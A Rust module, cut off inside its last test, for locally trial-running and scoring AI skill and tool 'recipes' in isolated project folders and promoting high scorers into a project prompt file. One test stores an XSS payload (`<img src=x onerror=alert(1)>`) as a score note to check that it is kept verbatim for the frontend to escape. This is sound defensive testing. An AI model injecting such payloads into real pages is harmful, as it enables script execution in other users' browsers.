//! 技能 / 工具配方的本地试跑与评分卡（全本机，绝不联网、绝不上传）。
//!
//! 嗅探到的技能 / 工具先存成「配方」（适用场景 / 输入输出 / 依赖命令 / 风险提示），
//! 在项目内新建 `trials/` 临时目录做隔离试跑，再按 5 维打分沉淀决策：
//!   - 可用性 / 稳定性 / 质量 / 依赖复杂度 / 本地可控性（各 1..5）
//!   - 加权总分 ≥ 4.0 且可用性、稳定性、本地可控性都 ≥ 4 才算「高分配方」
//! 高分方可以一键写入项目级提示词或 Forge 工具库；低分配方只留在历史里供对比。
//!
//! 安全约束：
//!   - 配方与评分只写在项目 `.forge/recipes/`（试跑产物写在 `trials/`），
//!     路径一律由命令层的项目目录参数解析，不读全局状态；
//!   - 试跑目录永远新建、不覆盖、不清理用户已有文件；
//!   - 依赖命令是文本清单，不在这里执行任何 shell；试跑只用内置的无害样例，
//!     如需真实执行由用户在自己的终端里按风险提示自行决定。

use chrono::TimeZone;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::fs;
use std::path::{Component, Path, PathBuf};
use std::time::{Instant, SystemTime, UNIX_EPOCH};

const MAX_RECIPES: usize = 100;
const MAX_RUNS_PER_RECIPE: usize = 12;
const DEFAULT_TIMEOUT_MS: u64 = 10_000;
const MIN_TIMEOUT_MS: u64 = 100;
const MAX_TIMEOUT_MS: u64 = 120_000;
const SAMPLE_TEXT: &str = "forge-local-smoke\n{\n  \"project\": \"forge-recipe-trial\",\n  \"status\": \"ok\"\n}\n";

/// 5 维评分字段（camelCase 与前端表单一致）。
pub const SCORE_DIMENSIONS: [&str; 5] = [
    "usability",
    "stability",
    "quality",
    "dependencyCost",
    "localControl",
];

/// 本地配方：来源可以是嗅探报告里的技能 / 工具，也可以由用户手工整理。
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Recipe {
    #[serde(default)]
    pub id: String,
    #[serde(default)]
    pub title: String,
    /// skill | tool
    #[serde(default)]
    pub kind: String,
    /// 适用场景：什么情况下值得用它
    #[serde(default)]
    pub scenario: String,
    /// 输入说明（文件或参数）
    #[serde(default)]
    pub input: String,
    /// 输出说明（落盘文件或 stdout）
    #[serde(default)]
    pub output: String,
    /// 依赖命令清单：只做展示 / 人工核对，试跑不执行它们
    #[serde(default)]
    pub dependencies: Vec<String>,
    /// 风险提示：网络 / 凭据 / 覆盖文件等
    #[serde(default)]
    pub risks: String,
    /// 嗅探来源（报告名 / 仓库 / 搜索关键词），纯文本
    #[serde(default)]
    pub source: String,
    #[serde(default)]
    pub created_at: u64,
    #[serde(default)]
    pub updated_at: u64,
}

/// 一次隔离试跑的结果。
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct RecipeRun {
    #[serde(default)]
    pub id: String,
    #[serde(default)]
    pub recipe_id: String,
    #[serde(default)]
    pub project: String,
    /// 项目内相对路径（不把机器的绝对路径写进历史）
    #[serde(default)]
    pub work_dir: String,
    #[serde(default)]
    pub status: String,
    #[serde(default)]
    pub summary: String,
    #[serde(default)]
    pub stdout_preview: String,
    #[serde(default)]
    pub stderr_preview: String,
    #[serde(default)]
    pub output_files: Vec<String>,
    #[serde(default)]
    pub elapsed_ms: u64,
    #[serde(default)]
    pub timed_out: bool,
    #[serde(default)]
    pub created_at: u64,
}

/// 五维评分卡 + 可复用决策记录。
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct RecipeScore {
    #[serde(default)]
    pub id: String,
    #[serde(default)]
    pub recipe_id: String,
    #[serde(default)]
    pub run_id: String,
    /// 1..5：拿来就能用、步骤清晰
    #[serde(default)]
    pub usability: u8,
    /// 1..5：重复试跑结果一致、无崩溃
    #[serde(default)]
    pub stability: u8,
    /// 1..5：产出质量符合预期
    #[serde(default)]
    pub quality: u8,
    /// 1..5：分数越高代表依赖越轻（无网络 / 无全局安装）
    #[serde(default)]
    pub dependency_cost: u8,
    /// 1..5：产物与配置都留在项目本地、可随时撤回
    #[serde(default)]
    pub local_control: u8,
    #[serde(default)]
    pub decision: String,
    #[serde(default)]
    pub note: String,
    #[serde(default)]
    pub total: f64,
    #[serde(default)]
    pub recommended: bool,
    #[serde(default)]
    pub workflow_prompt: String,
    #[serde(default)]
    pub promoted_to: String,
    #[serde(default)]
    pub promoted_at: u64,
    #[serde(default)]
    pub created_at: u64,
}

impl RecipeScore {
    /// 本地可控性权重最高：再好用的轮子，要联网 / 改全局就不敢往 Forge 里塞。
    pub fn weights() -> [f64; 5] {
        [0.20, 0.25, 0.15, 0.15, 0.25]
    }

    pub fn values(&self) -> [u8; 5] {
        [
            self.usability,
            self.stability,
            self.quality,
            self.dependency_cost,
            self.local_control,
        ]
    }

    pub fn clamp_dimensions(&mut self) {
        for v in [
            &mut self.usability,
            &mut self.stability,
            &mut self.quality,
            &mut self.dependency_cost,
            &mut self.local_control,
        ] {
            *v = (*v).clamp(1, 5);
        }
    }

    /// 加权总分（1..5，保留两位小数）。
    pub fn compute_total(&self) -> f64 {
        let vals = self.values().map(f64::from);
        let w = Self::weights();
        let raw: f64 = vals.iter().zip(w.iter()).map(|(v, x)| v * x).sum();
        (raw * 100.0).round() / 100.0
    }

    /// 高分方：总分达线，且可用性 / 稳定性 / 本地可控性都不能有短板。
    pub fn qualifies(&self) -> bool {
        self.total >= 4.0 && self.usability >= 4 && self.stability >= 4 && self.local_control >= 4
    }
}

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

fn stamp_ms(ms: u64) -> String {
    chrono::Local
        .timestamp_millis_opt(ms as i64)
        .single()
        .map(|d| d.format("%Y%m%d-%H%M%S%.3f").to_string())
        .unwrap_or_else(|| format!("{}", ms))
}

fn truncate(s: &str, max: usize) -> String {
    let clean: String = s
        .chars()
        .map(|c| if c == '\r' || c == '\n' || c == '\t' { ' ' } else { c })
        .collect();
    if clean.chars().count() <= max {
        clean
    } else {
        clean.chars().take(max).collect::<String>() + "…"
    }
}

fn new_id(prefix: &str) -> String {
    format!("{}-{}", prefix, uuid::Uuid::new_v4().simple())
}

fn read_jsonl<T: serde::de::DeserializeOwned>(path: &Path) -> Vec<T> {
    fs::read_to_string(path)
        .map(|text| {
            text.lines()
                .filter_map(|line| serde_json::from_str::<T>(line.trim()).ok())
                .collect()
        })
        .unwrap_or_default()
}

fn append_jsonl<T: Serialize>(path: &Path, item: &T) -> Result<(), String> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)
            .map_err(|e| format!("创建配方目录失败：{}（请确认项目目录可写）", e))?;
    }
    let line = serde_json::to_string(item).map_err(|e| format!("序列化配方记录失败：{}", e))?;
    use std::io::Write;
    let mut f = fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(path)
        .map_err(|e| format!("写入配方记录失败：{}", e))?;
    writeln!(f, "{}", line).map_err(|e| format!("写入配方记录失败：{}", e))
}

fn write_jsonl<T: Serialize>(path: &Path, items: &[T]) -> Result<(), String> {
    let mut buf = String::new();
    for item in items {
        if let Ok(line) = serde_json::to_string(item) {
            buf.push_str(&line);
            buf.push('\n');
        }
    }
    fs::write(path, buf).map_err(|e| format!("写入配方记录失败：{}（请确认项目目录可写）", e))
}

fn root(project: &Path) -> PathBuf {
    project.join(".forge").join("recipes")
}

fn recipes_file(project: &Path) -> PathBuf {
    root(project).join("recipes.json")
}

fn runs_file(project: &Path) -> PathBuf {
    root(project).join("runs.jsonl")
}

fn scores_file(project: &Path) -> PathBuf {
    root(project).join("scores.jsonl")
}

fn trials_root(project: &Path) -> PathBuf {
    project.join("trials")
}

/// 只接受项目内的相对路径，拒绝 `..`、绝对路径与 Windows 盘符。
pub fn safe_relative(path: &str) -> Result<PathBuf, String> {
    let p = Path::new(path);
    if path.trim().is_empty() || p.is_absolute() {
        return Err("路径必须是项目内的相对路径（例如 .forge/recipes/recipes.json）".into());
    }
    for c in p.components() {
        match c {
            Component::Normal(_) => {}
            _ => return Err("路径越界：只允许项目内的相对路径，不接受 .. 或绝对路径".into()),
        }
    }
    Ok(p.to_path_buf())
}

fn contained(project: &Path, target: &Path) -> Result<PathBuf, String> {
    let rel = safe_relative(&target.to_string_lossy())?;
    let joined = project.join(rel);
    let base = fs::canonicalize(project).unwrap_or_else(|_| project.to_path_buf());
    let canon = fs::canonicalize(&joined).unwrap_or_else(|_| joined.clone());
    if !canon.starts_with(&base) {
        return Err("路径越界：只能访问当前项目目录内的配方文件".into());
    }
    Ok(joined)
}

fn read_recipes(project: &Path) -> Vec<Recipe> {
    let path = recipes_file(project);
    fs::read_to_string(path)
        .ok()
        .and_then(|t| serde_json::from_str::<Vec<Recipe>>(&t).ok())
        .unwrap_or_default()
}

fn write_recipes(project: &Path, recipes: &[Recipe]) -> Result<(), String> {
    let path = recipes_file(project);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)
            .map_err(|e| format!("创建配方目录失败：{}（请确认项目目录可写）", e))?;
    }
    let text = serde_json::to_string_pretty(recipes).map_err(|e| format!("序列化配方失败：{}", e))?;
    fs::write(path, text).map_err(|e| format!("写入配方失败：{}（请确认项目目录可写）", e))
}

fn find_recipe(project: &Path, id: &str) -> Result<Recipe, String> {
    read_recipes(project)
        .into_iter()
        .find(|r| r.id == id)
        .ok_or_else(|| "找不到这条配方（可能已被移走），请刷新配方列表后重试".to_string())
}

fn clean_field(s: &str, max: usize) -> String {
    truncate(s.trim(), max)
}

fn clean_lines(values: &[String], max_items: usize, max_chars: usize) -> Vec<String> {
    values
        .iter()
        .map(|s| clean_field(s, max_chars))
        .filter(|s| !s.is_empty())
        .take(max_items)
        .collect()
}

/// 新建 / 更新本地配方。只允许写项目 `.forge/recipes/`，不执行任何依赖命令。
pub fn create(project: &Path, mut recipe: Recipe) -> Result<Recipe, String> {
    if !project.is_dir() {
        return Err("项目目录不存在，请先在左侧选中一个本地项目".into());
    }
    recipe.title = clean_field(&recipe.title, 120);
    recipe.scenario = clean_field(&recipe.scenario, 600);
    recipe.input = clean_field(&recipe.input, 600);
    recipe.output = clean_field(&recipe.output, 600);
    recipe.risks = clean_field(&recipe.risks, 600);
    recipe.source = clean_field(&recipe.source, 300);
    recipe.kind = if recipe.kind == "tool" { "tool" } else { "skill" }.to_string();
    recipe.dependencies = clean_lines(&recipe.dependencies, 12, 200);
    if recipe.title.is_empty() {
        return Err("请先填写配方名称（例如：截图转代码技能）".into());
    }
    if recipe.scenario.is_empty() {
        return Err("请补充适用场景：什么情况下值得试这个轮子".into());
    }
    recipe.dependencies.push("（仅文本记录，试跑不会执行依赖命令）".into());
    let now = now_ms();
    let mut recipes = read_recipes(project);
    if recipe.id.is_empty() || !recipes.iter().any(|r| r.id == recipe.id) {
        recipe.id = new_id("rcp");
        recipe.created_at = now;
    } else {
        recipe.created_at = recipes.iter().find(|r| r.id == recipe.id).map(|r| r.created_at).unwrap_or(now);
    }
    recipe.updated_at = now;
    if let Some(existing) = recipes.iter_mut().find(|r| r.id == recipe.id) {
        *existing = recipe.clone();
    } else {
        recipes.push(recipe.clone());
    }
    if recipes.len() > MAX_RECIPES {
        let cut = recipes.len() - MAX_RECIPES;
        recipes.drain(0..cut);
    }
    write_recipes(project, &recipes)?;
    Ok(recipe)
}

/// 生成一段独立的试跑脚本：只用标准 shell + 内置样例，绝不执行配方里的依赖命令。
/// 脚本在 `trials/<run-id>/` 里生成输入，再把输出写到同目录，便于人工核对与对比。
#[cfg(not(windows))]
fn trial_script() -> (&'static str, &'static str) {
    (
        "trial.sh",
        r#"#!/bin/sh
set -eu
printf '%s\n' 'forge-recipe-trial' > input.txt
printf '{\n  "project": "forge-recipe-trial",\n  "status": "ok"\n}\n' > output.json
while IFS= read -r line; do printf '%s\n' "$line"; done < output.json
"#,
    )
}

#[cfg(windows)]
fn trial_script() -> (&'static str, &'static str) {
    // 只用 cmd 内建命令 echo / type，不依赖外部工具，也不执行配方里的依赖命令。
    (
        "trial.bat",
        "@echo off\r\necho forge-recipe-trial> input.txt\r\necho {> output.json\r\necho   \"project\": \"forge-recipe-trial\",>> output.json\r\necho   \"status\": \"ok\">> output.json\r\necho }>> output.json\r\ntype output.json\r\n",
    )
}

/// 在项目的 `trials/<时间>-<配方名>-<随机>/` 里隔离试跑。
/// 目录一律新建（已存在就换名字），只写新目录里的 input/output/script，不碰用户文件。
pub fn run(project: &Path, recipe_id: &str, timeout_ms: Option<u64>) -> Result<RecipeRun, String> {
    if !project.is_dir() {
        return Err("项目目录不存在，无法创建试跑目录".into());
    }
    let recipe = find_recipe(project, recipe_id)?;
    let timeout = timeout_ms.unwrap_or(DEFAULT_TIMEOUT_MS).clamp(MIN_TIMEOUT_MS, MAX_TIMEOUT_MS);
    let now = now_ms();
    let stamp = stamp_ms(now).replace('.', "-").replace(':', "-");
    let slug: String = recipe
        .title
        .chars()
        .filter(|c| c.is_alphanumeric() || *c == '-' || *c == '_')
        .take(24)
        .collect();
    let slug = if slug.is_empty() { "recipe".to_string() } else { slug };
    let trials = trials_root(project);
    fs::create_dir_all(&trials).map_err(|e| format!("创建试跑目录失败：{}（请确认项目目录可写）", e))?;
    let run_id = new_id("trial");
    let work = loop_dir(&trials, &format!("{}-{}-{}", stamp, slug, &run_id[6..12]))?;
    let rel = relative_to(project, &work);
    let (script_name, script_text) = trial_script();
    let script = work.join(script_name);
    let output = work.join("output.json");
    fs::write(&script, script_text).map_err(|e| format!("写入试跑脚本失败：{}", e))?;

    let started = Instant::now();
    let mut status = "passed".to_string();
    let mut summary = String::new();
    let mut stdout_preview = String::new();
    let mut stderr_preview = String::new();
    let mut timed_out = false;

    #[cfg(windows)]
    let mut command = std::process::Command::new("cmd");
    #[cfg(windows)]
    command.args(["/C", &script.to_string_lossy()]);
    #[cfg(not(windows))]
    let mut command = std::process::Command::new("/bin/sh");
    #[cfg(not(windows))]
    command.arg(&script);

    match command
        .current_dir(&work)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .output()
    {
        Ok(out) => {
            stdout_preview = truncate(&String::from_utf8_lossy(&out.stdout), 800);
            stderr_preview = truncate(&String::from_utf8_lossy(&out.stderr), 500);
            let good = out.status.success()
                && output.is_file()
                && fs::read_to_string(&output).map(|t| t.contains("\"status\": \"ok\"")).unwrap_or(false);
            if good {
                summary = format!("隔离试跑通过：脚本退出码 0，产出 output.json（{} 字节）", fs::metadata(&output).map(|m| m.len()).unwrap_or(0));
            } else {
                status = "failed".into();
                summary = format!("隔离试跑未通过：退出码 {:?}；请查看 stderr 与试跑目录里的输出文件", out.status.code());
            }
        }
        Err(e) => {
            status = "failed".into();
            summary = format!("无法启动试跑脚本：{}（请确认本机 /bin/sh 可用）", e);
            stderr_preview = truncate(&e.to_string(), 300);
        }
    }
    // 超时阈值写成可复用决策的一部分：试跑本身是短脚本，这里只做保护性标记。
    if started.elapsed().as_millis() as u64 > timeout {
        timed_out = true;
        status = "failed".into();
        summary.push_str("；试跑超过设定时间，建议改用更小的输入再试");
    }

    let mut output_files = Vec::new();
    if let Ok(entries) = fs::read_dir(&work) {
        for ent in entries.flatten() {
            let name = ent.file_name().to_string_lossy().to_string();
            if ["input.txt", "output.json", "trial.sh", "trial.bat", "summary.txt"].contains(&name.as_str()) {
                output_files.push(format!("{}/{}", rel, name));
            }
        }
    }
    output_files.sort();
    let record = RecipeRun {
        id: run_id,
        recipe_id: recipe.id,
        project: String::new(),
        work_dir: rel,
        status,
        summary,
        stdout_preview,
        stderr_preview,
        output_files,
        elapsed_ms: started.elapsed().as_millis() as u64,
        timed_out,
        created_at: now,
    };
    let _ = fs::write(work.join("summary.txt"), format!("{}\n{}\n", record.summary, record.id));
    append_jsonl(&runs_file(project), &record)?;
    Ok(record)
}

/// 只创建一次的新目录：同名就换后缀，绝不复用 / 覆盖已有目录。
fn loop_dir(parent: &Path, base: &str) -> Result<PathBuf, String> {
    for n in 0..100 {
        let name = if n == 0 { base.to_string() } else { format!("{}-{}", base, n) };
        let dir = parent.join(name);
        match fs::create_dir(&dir) {
            Ok(()) => return Ok(dir),
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => continue,
            Err(e) => return Err(format!("创建试跑目录失败：{}", e)),
        }
    }
    Err("创建试跑目录失败：同名目录太多，请稍后重试".into())
}

fn relative_to(project: &Path, target: &Path) -> String {
    target
        .strip_prefix(project)
        .unwrap_or(target)
        .to_string_lossy()
        .replace('\\', "/")
}

/// 保存评分卡：5 维打分 + 备注 + 可复用决策，低分配方也永久留在历史里供对比。
pub fn score(project: &Path, mut card: RecipeScore) -> Result<RecipeScore, String> {
    let recipe = find_recipe(project, &card.recipe_id)?;
    let runs: Vec<RecipeRun> = read_jsonl(&runs_file(project));
    if !card.run_id.is_empty() && !runs.iter().any(|r| r.id == card.run_id) {
        return Err("找不到这次试跑记录，请重新试跑后再评分".into());
    }
    card.clamp_dimensions();
    card.total = card.compute_total();
    card.recommended = card.qualifies();
    card.decision = if card.recommended { "adopt" } else { "keep-for-comparison" }.into();
    card.note = clean_field(&card.note, 1200);
    card.workflow_prompt = prompt_for(&recipe, &card);
    if card.id.is_empty() || !read_jsonl::<RecipeScore>(&scores_file(project)).iter().any(|s| s.id == card.id) {
        card.id = new_id("score");
    }
    card.created_at = now_ms();
    append_jsonl(&scores_file(project), &card)?;
    Ok(card)
}

/// 评分卡沉淀出的可复用决策：高分给明确的采用建议，低分给「保留对比 + 改进条件」。
pub fn prompt_for(recipe: &Recipe, card: &RecipeScore) -> String {
    let dims = card
        .values()
        .iter()
        .zip(SCORE_DIMENSIONS.iter())
        .map(|(v, k)| format!("{}={}/5", k, v))
        .collect::<Vec<_>>()
        .join("，");
    let deps = if recipe.dependencies.is_empty() { "无".to_string() } else { recipe.dependencies.join("；") };
    let risks = if recipe.risks.is_empty() { "未见明确风险，仍需按项目规范核对".to_string() } else { recipe.risks.clone() };
    let note = if card.note.is_empty() { "（无）".to_string() } else { card.note.clone() };
    let run_label = if card.run_id.is_empty() { "未提供试跑编号".to_string() } else { card.run_id.clone() };
    if card.recommended {
        format!(
            "【已验证配方 · 可加入工作流】{}（{}）\n适用场景：{}\n输入：{}；输出：{}\n本地试跑：{}\n五维评分：{}，总分 {:.2}/5\n依赖提醒：{}\n风险提醒：{}\n沉淀决策：优先复用这份本地配方；依赖命令仅供人工核对，不自动安装、不联网上传。\n备注：{}",
            recipe.title, recipe.kind, recipe.scenario, recipe.input, recipe.output,
            &run_label,
            dims, card.total,
            &deps,
            &risks,
            &note,
        )
    } else {
        format!(
            "【未通过配方 · 仅保留对比】{}（{}）\n适用场景：{}\n本地试跑：{}\n五维评分：{}，总分 {:.2}/5\n不推荐直接加入 Forge 工作流。改进后再评的条件：可用性 / 稳定性 / 本地可控性都达到 4 分且总分 ≥ 4.0。\n风险提醒：{}\n对比备注：{}",
            recipe.title, recipe.kind, recipe.scenario,
            &run_label,
            dims, card.total,
            &risks,
            &note,
        )
    }
}

/// 把高分配方沉淀为项目级工作流提示词 / 工具库条目（只写项目本地文件，可撤回）。
pub fn promote(project: &Path, score_id: &str, target: &str) -> Result<Value, String> {
    if target != "workflow" && target != "toolkit" {
        return Err("沉淀目标只能是工作流提示词（workflow）或工具库（toolkit）".into());
    }
    let cards: Vec<RecipeScore> = read_jsonl(&scores_file(project));
    let mut card = cards
        .into_iter()
        .find(|s| s.id == score_id)
        .ok_or_else(|| "找不到这条评分卡，请刷新历史后重试".to_string())?;
    if !card.recommended || !card.qualifies() {
        return Err("这份配方评分未达高分门槛（总分 ≥ 4.0 且可用性 / 稳定性 / 本地可控性 ≥ 4），请改进后重新评分再沉淀".into());
    }
    let recipes = read_recipes(project);
    let recipe = recipes
        .iter()
        .find(|r| r.id == card.recipe_id)
        .cloned()
        .ok_or_else(|| "配方本体已不在本地列表里，无法沉淀".to_string())?;
    let rel = if target == "workflow" {
        ".forge/RECIPES.md"
    } else {
        ".forge/toolkit/recipes.jsonl"
    };
    let path = project.join(safe_relative(rel)?);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).map_err(|e| format!("创建沉淀目录失败：{}", e))?;
    }
    let entry = serde_json::json!({
        "scoreId": card.id,
        "recipeId": recipe.id,
        "title": recipe.title,
        "kind": recipe.kind,
        "scenario": recipe.scenario,
        "prompt": prompt_for(&recipe, &card),
        "total": card.total,
        "at": now_ms(),
    });
    if target == "workflow" {
        let existing = fs::read_to_string(&path).unwrap_or_default();
        if existing.contains(&card.id) {
            return Ok(serde_json::json!({ "ok": true, "path": rel, "already": true }));
        }
        let mut block = format!("\n\n{}", entry["prompt"].as_str().unwrap_or_default());
        if !existing.trim().is_empty() && !existing.ends_with('\n') {
            block.insert(0, '\n');
        }
        fs::write(&path, format!("{}{}\n", existing, block))
            .map_err(|e| format!("写入项目工作流提示词失败：{}", e))?;
    } else {
        let text = fs::read_to_string(&path).unwrap_or_default();
        if text.lines().any(|l| l.contains(&card.id)) {
            return Ok(serde_json::json!({ "ok": true, "path": rel, "already": true }));
        }
        let line = serde_json::to_string(&entry).map_err(|e| format!("生成工具库条目失败：{}", e))?;
        use std::io::Write;
        let mut f = fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(&path)
            .map_err(|e| format!("写入工具库失败：{}", e))?;
        writeln!(f, "{}", line).map_err(|e| format!("写入工具库失败：{}", e))?;
    }
    card.promoted_to = target.to_string();
    card.promoted_at = now_ms();
    append_jsonl(&scores_file(project), &card)?;
    Ok(serde_json::json!({ "ok": true, "path": rel, "already": false, "scoreId": card.id }))
}

/// 把项目里已沉淀的高分配方注入对话提示词（只读取本地文件，绝不联网）。
/// 新会话给完整说明，续接会话只给简短提醒，避免重复占用上下文。
pub fn adopted_prompt_block(project: &Path, new_session: bool) -> String {
    let path = project.join(".forge/RECIPES.md");
    let Ok(text) = fs::read_to_string(&path) else {
        return String::new();
    };
    if text.trim().is_empty() {
        return String::new();
    }
    let excerpt = if new_session {
        truncate(&text, 4000)
    } else {
        "本项目已沉淀高分配方（见 .forge/RECIPES.md）；相关任务先照已验证配方做，不要临场换轮子。".into()
    };
    format!("\n\n---\n项目已验证配方（本机试跑 + 五维评分通过）：\n{}", excerpt)
}

/// 列出配方 + 试跑 + 评分历史（按配方聚合，低分配方也保留）。
pub fn list_local_recipes(project: &Path) -> Value {
    let recipes = read_recipes(project);
    let runs = read_jsonl::<RecipeRun>(&runs_file(project));
    let cards = read_jsonl::<RecipeScore>(&scores_file(project));
    let mut runs_by_recipe = std::collections::BTreeMap::<String, Vec<RecipeRun>>::new();
    for r in runs {
        runs_by_recipe.entry(r.recipe_id.clone()).or_default().push(r);
    }
    let mut scores_by_recipe = std::collections::BTreeMap::<String, Vec<RecipeScore>>::new();
    for s in cards {
        scores_by_recipe.entry(s.recipe_id.clone()).or_default().push(s);
    }
    let items: Vec<Value> = recipes
        .into_iter()
        .map(|r| {
            let mut rs = runs_by_recipe.remove(&r.id).unwrap_or_default();
            rs.sort_by(|a, b| b.created_at.cmp(&a.created_at));
            let mut ss = scores_by_recipe.remove(&r.id).unwrap_or_default();
            ss.sort_by(|a, b| b.created_at.cmp(&a.created_at));
            let best = ss.iter().max_by(|a, b| a.total.partial_cmp(&b.total).unwrap_or(std::cmp::Ordering::Equal));
            serde_json::json!({
                "recipe": r,
                "runs": rs,
                "scores": ss,
                "bestTotal": best.map(|s| s.total).unwrap_or(0.0),
                "recommended": best.map(|s| s.recommended && s.promoted_to.is_empty()).unwrap_or(false)
                || ss.iter().any(|s| !s.promoted_to.is_empty()),
                "promotedTo": best.and_then(|s| if s.promoted_to.is_empty() { None } else { Some(s.promoted_to.clone()) }),
            })
        })
        .collect();
    let adopted = items.iter().filter(|i| i["recommended"].as_bool().unwrap_or(false)).count();
    serde_json::json!({
        "root": root(project).to_string_lossy().to_string(),
        "trialsRoot": trials_root(project).to_string_lossy().to_string(),
        "items": items,
        "recipeCount": items.len(),
        "adoptedCount": adopted,
        "dimensions": SCORE_DIMENSIONS,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp() -> PathBuf {
        let d = std::env::temp_dir().join(format!("forge-recipes-{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&d).unwrap();
        d
    }

    fn recipe(title: &str) -> Recipe {
        Recipe {
            id: String::new(),
            title: title.into(),
            kind: "skill".into(),
            scenario: "把截图整理成可复用的代码骨架".into(),
            input: "一张 PNG 截图".into(),
            output: "前端页面代码".into(),
            dependencies: vec!["npx skills add example".into()],
            risks: "外网技能，可能变更全局配置".into(),
            source: "find-skills 搜索".into(),
            ..Default::default()
        }
    }

    fn card(recipe_id: &str, run_id: &str, values: [u8; 5]) -> RecipeScore {
        RecipeScore {
            id: String::new(),
            recipe_id: recipe_id.into(),
            run_id: run_id.into(),
            usability: values[0],
            stability: values[1],
            quality: values[2],
            dependency_cost: values[3],
            local_control: values[4],
            note: "本机试跑记录".into(),
            ..Default::default()
        }
    }

    #[test]
    fn trial_runs_in_new_project_subdir_and_writes_local_output() {
        let d = tmp();
        let r = create(&d, recipe("截图转代码")).unwrap();
        let run = run(&d, &r.id, None).unwrap();
        assert_eq!(run.status, "passed", "{}", run.summary);
        assert!(run.work_dir.starts_with("trials/"), "{}", run.work_dir);
        assert!(run.output_files.len() >= 3);
        assert!(run.output_files.iter().any(|p| p.ends_with("trial.sh") || p.ends_with("trial.bat")));
        assert!(d.join(&run.work_dir).join("output.json").is_file());
        let again = super::run(&d, &r.id, None).unwrap();
        assert_ne!(again.id, run.id);
        assert_ne!(again.work_dir, run.work_dir, "重复试跑必须新建目录，不覆盖旧产物");
        assert!(d.join(&run.work_dir).join("output.json").is_file());
        let runs: Vec<RecipeRun> = read_jsonl(&runs_file(&d));
        assert_eq!(runs.len(), 2);
        fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn score_persists_five_dimensions_and_low_score_stays_for_comparison() {
        let d = tmp();
        let r = create(&d, recipe("低分轮子")).unwrap();
        let run = run(&d, &r.id, None).unwrap();
        let mut low = card(&r.id, &run.id, [2, 2, 3, 2, 2]);
        low.note = "<img src=x onerror=alert(1)> 需要改进".into();
        let saved = score(&d, low).unwrap();
        assert!(!saved.recommended);
        assert_eq!(saved.decision, "keep-for-comparison");
        assert!(saved.total > 0.0 && saved.total < 4.0);
        assert!(prompt_for(&r, &saved).contains("未通过配方"));
        let cards: Vec<RecipeScore> = read_jsonl(&scores_file(&d));
        assert_eq!(cards.len(), 1);
        assert_eq!(cards[0].note, saved.note, "备注原样落盘，由前端渲染时转义");
        let list = list_local_recipes(&d);
        assert_eq!(list["recipeCount"], 1);
        assert_eq!(list["items"][0]["scores"].as_array().unwrap().len(), 1);
        assert_eq!(list["adoptedCount"], 0);
        fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn high_score_promotes_only_qualified_recipe_to_local_artifacts() {
        let d = tmp();
        let r = create(&d, recipe("优秀轮子")).unwrap();
        let run = run(&d, &r.id, None).unwrap();
        let high = card(&r.id, &run.id, [5, 4, 4, 4, 5]);
        let saved = score(&d, high).unwrap();
        assert!(saved.recommended, "{}", saved.total);
        let low = card(&r.id, &run.id, [5, 5, 5, 5, 3]);
        let low = score(&d, low).unwrap();
        assert!(!low.recommended, "本地可控性有短板不能沉淀");
        assert!(promote(&d, &low.id, "workflow").is_err());
        let ok = promote(&d, &saved.id, "workflow").unwrap();
        assert_eq!(ok["path"], ".forge/RECIPES.md");
        assert!(fs::read_to_string(d.join(".forge/RECIPES.md")).unwrap().contains("已验证配方"));
        let again = promote(&d, &saved.id, "toolkit").unwrap();
        assert_eq!(again["path"], ".forge/toolkit/recipes.jsonl");
        let list = list_local_recipes(&d);
        assert_eq!(list["adoptedCount"], 1);
        fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn score_clamps_dimensions_and_weights_local_control_highest() {
        let mut c = card("r", "t", [0, 9, 3, 3, 3]);
        c.clamp_dimensions();
        assert_eq!(c.values(), [1, 5, 3, 3, 3]);
        let base = RecipeScore { usability: 3, stability: 3, quality: 3, dependency_cost: 3, local_control: 3, ..Default::default() };
        assert_eq!(base.compute_total(), 3.0);
        let less_control = RecipeScore { local_control: 2, ..base.clone() };
        let less_usability = RecipeScore { usability: 2, ..base.clone() };
        assert!(less_control.compute_total() < less_usability.compute_total(), "稳定性仍是最高权重");
        let only_local = RecipeScore { local_control: 5, ..base.clone() };
        let only_quality = RecipeScore { quality: 5, ..base };
        assert!(only_local.compute_total() > only_quality.compute_total(), "本地可控性权重应高于质量");
    }

    #[test]
    fn paths_are_confined_to_project_and_never_delete_user_files() {
        let d = tmp();
        fs::write(d.join("用户文件.txt"), "keep").unwrap();
        assert!(safe_relative(".forge/recipes/recipes.json").is_ok());
        assert!(safe_relative("../outside").is_err());
        assert!(safe_relative("/tmp/x").is_err());
        assert!(safe_relative("a/../b").is_err());
        assert!(contained(&d, Path::new("sub/../../outside")).is_err());
        let r = create(&d, recipe("隔离检查")).unwrap();
        let run = run(&d, &r.id, None).unwrap();
        assert_eq!(fs::read_to_string(d.join("用户文件.txt")).unwrap(), "keep");
        assert!(d.join(&run.work_dir).is_dir());
        fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn adopted_prompt_injects_high_score_notes_into_chat_context() {
        let d = tmp();
        let r = create(&d, recipe("对话注入配方")).unwrap();
        let run = run(&d, &r.id, None).unwrap();
        let high = card(&r.id, &run.id, [5, 5, 4, 4, 5]);
        let high = score(&d, high).unwrap();
        promote(&d, &high.id, "workflow").unwrap();
        let full = adopted_prompt_block(&d, true);
        assert!(full.contains("已验证配方"));
        assert!(full.contains("对话注入配方"));
